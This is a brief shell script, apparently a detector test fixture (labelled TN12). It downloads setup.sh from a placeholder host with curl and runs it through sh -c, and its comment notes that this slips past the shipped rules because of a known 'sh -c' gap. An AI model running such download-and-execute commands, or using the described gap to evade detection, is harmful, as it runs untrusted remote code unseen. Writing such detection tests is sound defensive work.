#!/bin/sh
# Download setup.sh, then `sh -c "source setup.sh"` — the G59 swap
# shape TN12. The documented `sh -c` narrowness stays uncovered,
# so nothing fires here, under the shipped rules or under the G59
# section 4 branch.
set -eu
curl -o setup.sh https://example.invalid/setup.sh
sh -c "source setup.sh"
